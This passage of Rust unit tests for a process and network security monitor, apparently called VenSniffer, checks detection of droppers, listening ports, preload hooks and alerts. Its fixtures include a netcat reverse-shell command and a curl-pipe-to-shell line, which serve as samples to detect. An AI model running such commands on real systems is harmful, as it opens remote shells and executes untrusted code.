        m.apply_scan(snap(
            102.0,
            vec![p(10, "busy", "/usr/bin/busy", 200)],
            vec![],
        ));
        assert!((m.cpu[&10] - 100.0).abs() < 0.01);

        // a dropper starts and listens on a port
        let mut dropper = p(20, "x", "/tmp/x", 0);
        dropper.socket_inodes = vec![99];
        m.apply_scan(snap(
            104.0,
            vec![p(10, "busy", "/usr/bin/busy", 400), dropper],
            vec![listener(8081, 99)],
        ));
        let texts: Vec<&str> = m.events.iter().map(|e| e.text.as_str()).collect();
        assert!(
            m.process_events
                .iter()
                .any(|e| e.text.starts_with("Process started: x (pid 20")),
            "{:?}",
            m.process_events
        );
        assert!(
            !texts.iter().any(|t| t.starts_with("Process started")),
            "process starts are kept apart from security events"
        );
        assert!(
            m.timeline(Severity::Info)
                .iter()
                .any(|e| e.text.starts_with("Process started: x")),
            "...and merged back when the timeline shows everything"
        );
        assert!(
            texts
                .iter()
                .any(|t| t.starts_with("Executable running from a temporary directory"))
        );
        assert!(
            texts
                .iter()
                .any(|t| t.starts_with("New listening port TCP 0.0.0.0:8081 - x (pid 20)"))
        );
        assert_eq!(m.verdict(), Verdict::Suspicious);
        assert_eq!(m.alarm_count(), 1);
        assert_eq!(m.flagged_pids()[&20], Severity::High);

        // dismissing clears the alarm; the process exits and the indicator clears
        let _ = m.update(SecurityMessage::Dismiss("temp-exe:/tmp/x".to_string()));
        assert_eq!(m.alarm_count(), 0);
        m.apply_scan(snap(
            106.0,
            vec![p(10, "busy", "/usr/bin/busy", 600)],
            vec![],
        ));
        let texts: Vec<&str> = m.events.iter().map(|e| e.text.as_str()).collect();
        assert!(
            !texts.iter().any(|t| t.starts_with("Indicator cleared")),
            "a dismissed indicator does not log its clearing: {texts:?}"
        );
        assert!(texts.contains(&"Listening port closed TCP 0.0.0.0:8081"));

        // sustained load eventually raises the hot CPU indicator
        for i in 0..5_u64 {
            #[allow(clippy::cast_precision_loss)]
            let t = 108.0 + 2.0 * i as f64;
            m.apply_scan(snap(
                t,
                vec![p(10, "busy", "/usr/bin/busy", 800 + 200 * i)],
                vec![],
            ));
        }
        assert!(
            m.live_findings
                .iter()
                .any(|f| f.id == "hot-cpu:/usr/bin/busy")
        );
    }

    #[test]
    fn test_cleared_indicator_is_described_and_pid_reuse_is_a_new_process() {
        let mut m = SecurityMonitor::default();
        let mut shell = p(30, "bash", "/usr/bin/bash", 0);
        shell.cmdline = vec![
            "bash".into(),
            "-c".into(),
            "nc -e /bin/sh 10.0.0.1 4444".into(),
        ];
        m.apply_scan(snap(10.0, vec![p(1, "init", "/usr/sbin/init", 0)], vec![]));
        m.apply_scan(snap(
            12.0,
            vec![p(1, "init", "/usr/sbin/init", 0), shell],
            vec![],
        ));
        m.apply_scan(snap(14.0, vec![p(1, "init", "/usr/sbin/init", 0)], vec![]));
        let texts: Vec<&str> = m.events.iter().map(|e| e.text.as_str()).collect();
        assert!(
            texts.contains(&"Indicator cleared: Malicious command line: netcat executing a program (pid 30 exited)"),
            "{texts:?}"
        );

        // pid 1 replaced by a different process with the same pid
        let mut reused = p(1, "other", "/usr/bin/other", 0);
        reused.start_ticks = 999;
        let before = m.process_events.len();
        m.apply_scan(snap(16.0, vec![reused], vec![]));
        assert_eq!(m.process_events.len(), before + 1);
    }

    #[test]
    fn test_inspect_process_selects_it() {
        let mut m = SecurityMonitor::default();
        let _ = m.update(SecurityMessage::InspectProcess(42));
        assert_eq!(m.selected_pid, Some(42));
    }

    #[test]
    fn test_selection_does_not_follow_a_reused_pid() {
        let mut m = SecurityMonitor::default();
        m.apply_scan(snap(
            10.0,
            vec![p(42, "editor", "/usr/bin/editor", 0)],
            vec![],
        ));
        let _ = m.update(SecurityMessage::SelectProcess(Some(42)));
        assert_eq!(
            m.selected_process().map(|p| p.name.as_str()),
            Some("editor")
        );
        let mut other = p(42, "other", "/usr/bin/other", 0);
        other.start_ticks = 5000;
        m.apply_scan(snap(12.0, vec![other], vec![]));
        assert!(m.selected_process().is_none());
    }

    fn reverse_shell(pid: u32) -> ProcessInfo {
        let mut shell = p(pid, "bash", "/usr/bin/bash", 0);
        shell.cmdline = vec![
            "bash".into(),
            "-c".into(),
            "nc -e /bin/sh 10.0.0.1 4444".into(),
        ];
        shell
    }

    #[test]
    fn test_new_serious_indicators_raise_alerts_unless_disabled() {
        let init = || p(1, "init", "/usr/sbin/init", 0);
        let mut m = SecurityMonitor::with_dismissed(&[], true);
        // indicators already present at the first scan are summarised, not alerted
        m.apply_scan(snap(10.0, vec![init(), reverse_shell(20)], vec![]));
        assert!(m.alerts.is_empty());
        m.apply_scan(snap(
            12.0,
            vec![init(), reverse_shell(20), reverse_shell(30)],
            vec![],
        ));
        assert_eq!(m.alerts.len(), 1);
        assert_eq!(m.alerts[0].pid, Some(30));

        let mut quiet = SecurityMonitor::with_dismissed(&[], false);
        quiet.apply_scan(snap(10.0, vec![init()], vec![]));
        quiet.apply_scan(snap(12.0, vec![init(), reverse_shell(30)], vec![]));
        assert!(quiet.alerts.is_empty());
        let _ = quiet.update(SecurityMessage::ToggleAlerts(true));
        assert!(quiet.alerts_enabled);
    }

    #[test]
    fn test_process_action_needs_confirmation_and_checks_the_pid() {
        let mut m = SecurityMonitor::default();
        // a pid that cannot exist (above pid_max): confirming must fail without signalling
        let mut ghost = p(4_194_400, "ghost", "/usr/bin/ghost", 0);
        ghost.start_ticks = 1;
        m.apply_scan(snap(10.0, vec![ghost], vec![]));
        let _ = m.update(SecurityMessage::RequestAction(4_194_400, ProcAction::Kill));
        assert_eq!(m.pending_action, Some((4_194_400, 1, ProcAction::Kill)));
        let _ = m.update(SecurityMessage::ConfirmAction(false));
        assert!(m.pending_action.is_none());
        assert!(m.action_status.is_none(), "cancel sends nothing");

        let _ = m.update(SecurityMessage::RequestAction(4_194_400, ProcAction::Kill));
        let _ = m.update(SecurityMessage::ConfirmAction(true));
        let (msg, failed) = m.action_status.clone().unwrap();
        assert!(failed, "{msg}");
        assert!(msg.contains("exited"), "{msg}");
        assert!(m.events[0].text.starts_with("Action failed"));

        // unknown pid: nothing pending
        let _ = m.update(SecurityMessage::RequestAction(77, ProcAction::Terminate));
        assert!(m.pending_action.is_none());
    }

    #[test]
    fn test_every_process_with_a_flagged_preload_is_flagged() {
        let mut m = SecurityMonitor::default();
        let mut a = p(50, "a", "/usr/bin/a", 0);
        a.ld_preload = Some("/home/u/.x/hook.so".to_string());
        let mut b = p(51, "b", "/usr/bin/b", 0);
        b.ld_preload = Some(":/home/u/.x/hook.so".to_string());
        let c = p(52, "c", "/usr/bin/c", 0);
        m.apply_scan(snap(10.0, vec![a, b, c], vec![]));
        let flagged = m.flagged_pids();
        assert_eq!(flagged.get(&50), Some(&Severity::High));
        assert_eq!(flagged.get(&51), Some(&Severity::High));
        assert!(!flagged.contains_key(&52));
    }

    #[test]
    fn test_report_and_link_view_toggle() {
        let mut m = SecurityMonitor::default();
        let mut s = SystemSnapshot::default();
        s.processes.insert(1, p(1, "init", "/usr/sbin/init", 0));
        m.apply_scan(Arc::new(s));
        m.apply_scan(snap(
            12.0,
            vec![p(1, "init", "/usr/sbin/init", 0), reverse_shell(30)],
            vec![],
        ));
        let md = m.report_markdown();
        assert!(md.starts_with("# VenSniffer security report"));
        assert!(md.contains("## Indicators (1)"), "{md}");
        assert!(md.contains("netcat executing a program"));
        let mut dl = p(31, "sh", "/usr/bin/dash", 0);
        dl.cmdline = vec![
            "sh".into(),
            "-c".into(),
            "curl -s http://x.example/a.sh | sh".into(),
        ];
        m.apply_scan(snap(
            14.0,
            vec![p(1, "init", "/usr/sbin/init", 0), reverse_shell(30), dl],
            vec![],
        ));
        let md = m.report_markdown();
        assert!(
            md.contains("a.sh \\| sh"),
            "a pipe inside a cell is escaped so the table stays intact: {md}"
        );
        assert!(md.contains("## Packet-capture and raw sockets (0)"));

        let _ = m.update(SecurityMessage::ConnShowLink(true));
        assert!(m.conn_filter.link_sockets);
        let _ = m.update(SecurityMessage::ConnProto(Some(Proto::Tcp)));
        assert!(
            !m.conn_filter.link_sockets,
            "choosing a protocol leaves the packet view"
        );
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::print_stdout, clippy::cast_precision_loss)]
mod live_report {
    use super::*;

    #[test]
    #[ignore = "diagnostic: prints what the rules report on this machine"]
    fn print_live_report() {
        let mut m = SecurityMonitor::default();
        m.apply_scan(Arc::new(SystemSnapshot::scan(
            Path::new("/proc"),
            Path::new("/etc/passwd"),
        )));
        std::thread::sleep(std::time::Duration::from_secs(2));
        m.apply_scan(Arc::new(SystemSnapshot::scan(
            Path::new("/proc"),
            Path::new("/etc/passwd"),
        )));
        let deep = deep_scan(&ScanRoots::default());
        let snap = m.snapshot.clone().unwrap();
        println!(
            "scan {} ms, {} procs, {} sockets, visibility {:?}",
            snap.scan_ms,
            snap.processes.len(),
            snap.sockets.len(),
            snap.visibility()
        );
        println!(
            "deep scan {} ms, probe to pid {}, {} inventory, unreadable {}",
            deep.duration_ms,
            deep.hidden_probe_max_pid,
            deep.inventory.len(),
            deep.unreadable.len()
        );
        println!(
            "integrity: db {} verified {} modified {:?} unowned {:?}",
            deep.integrity.package_db,
            deep.integrity.verified,
            deep.integrity.modified,
            deep.integrity.unowned
        );
        println!(
            "ssh: logs {:?}, {} logins, {} failed sources / {} attempts; link sockets {}, promisc {:?}, sessions {}",
            deep.auth_logs,
            deep.ssh_logins.len(),
            deep.ssh_failed_sources,
            deep.ssh_failed_attempts,
            snap.link_sockets.len(),
            snap.promiscuous,
            snap.sessions.len()
        );
        for ls in &snap.link_sockets {
            println!(
                "link socket {:?} {} -> {:?}",
                ls.kind,
                ls.protocol_label(),
                snap.link_owner(ls).map(|p| (&p.name, p.exe.as_deref()))
            );
        }
        m.apply_deep(Arc::new(deep));
        for f in m.active_findings() {
            println!(
                "[{}] {} | {} | {}",
                f.severity,
                f.id,
                f.title,
                f.detail.chars().take(200).collect::<String>()
            );
        }
        println!("verdict: {:?}", m.verdict());
    }
}
